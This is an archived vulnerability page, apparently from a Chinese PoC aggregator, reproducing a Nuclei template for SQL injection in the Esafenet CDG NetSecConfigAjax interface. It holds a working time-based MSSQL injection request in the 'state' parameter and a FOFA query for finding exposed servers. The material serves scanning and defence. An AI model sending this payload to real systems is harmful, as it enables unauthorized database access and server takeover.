---
title: 'esafenet-netsecconfigajax-sqli: Esafenet CDG NetSecConfigAjax - Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: esafenet
product: esafenetnetsecconfigajax
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-netsecconfigajax-sqli.yaml
biupoc_url: https://poc.biu.life/ti/cMb-mRVgoleO8vqSj2X8d9Nz7VktmWzrfmpWOUq3wg8KM7O0u6bT7Kc3qtUdbcKdwrVDLRxMRhpfbYDbdQNzcf8iVO9BBZ8cEk1wEzvvp5Cc9RNehbNv6u41
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-netsecconfigajax-sqli.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56775
- https://nvd.nist.gov/vuln/detail/CVE-2024-10611
- https://s4e.io/tools/esafenet-cdg-sql-injection
- https://vuldb.com/?submit.422233
- https://github.com/advisories/GHSA-r8j4-h2xg-f955
- https://feedly.com/cve/vendors/esafenet
- https://isc.sans.edu/diary/32364
---

# esafenet-netsecconfigajax-sqli: Esafenet CDG NetSecConfigAjax - Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cMb-mRVgoleO8vqSj2X8d9Nz7VktmWzrfmpWOUq3wg8KM7O0u6bT7Kc3qtUdbcKdwrVDLRxMRhpfbYDbdQNzcf8iVO9BBZ8cEk1wEzvvp5Cc9RNehbNv6u41) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：esafenetnetsecconfigajax
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The `state` parameter of the `NetSecConfigAjax` interface of the Yisaitong electronic document security management system does not pre-compile and adequately verify the incoming data, resulting in a SQL injection vulnerability in the interface. Malicious attackers may obtain the server through this vulnerability information or directly obtain server permissions.

## PoC

```yaml
id: esafenet-netsecconfigajax-sqli

info:
  name: Esafenet CDG NetSecConfigAjax - Sql Injection
  author: adeljck
  severity: high
  description: |
    The `state` parameter of the `NetSecConfigAjax` interface of the Yisaitong electronic document security management system does not pre-compile and adequately verify the incoming data, resulting in a SQL injection vulnerability in the interface. Malicious attackers may obtain the server through this vulnerability information or directly obtain server permissions.
  classification:
    cpe: cpe:2.3:a:esafenet:cdg:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: esafenet
    product: cdg
    fofa-query: title="电子文档安全管理系统",body="CDGServer3/"
  tags: esafenet,sqli,vuln

http:
  - raw:
      - |
        POST /CDGServer3/NetSecConfigAjax;Service HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        command=updateNetSec&state=123';if (select IS_SRVROLEMEMBER('sysadmin'))=1 WAITFOR DELAY '0:0:5'--

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type,"text/html")'
          - 'contains(body,"操作成功")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a004730450220244a7db11a141cc33c5646ac99db97b4e11efb54581802e730c8db192223f14a022100892c6b32b151e7635f412c37905d654daf1343348faae1f518ae1c257cd0e458:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_esafenet-netsecconfigajax-sqli-esafenet-cdg-netsecconfigajax-sql-injection.yaml`](../../pocs/2025/2025_esafenet-netsecconfigajax-sqli-esafenet-cdg-netsecconfigajax-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-netsecconfigajax-sqli.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56775
- https://nvd.nist.gov/vuln/detail/CVE-2024-10611
- https://s4e.io/tools/esafenet-cdg-sql-injection
- https://vuldb.com/?submit.422233
- https://github.com/advisories/GHSA-r8j4-h2xg-f955
- https://feedly.com/cve/vendors/esafenet
- https://isc.sans.edu/diary/32364
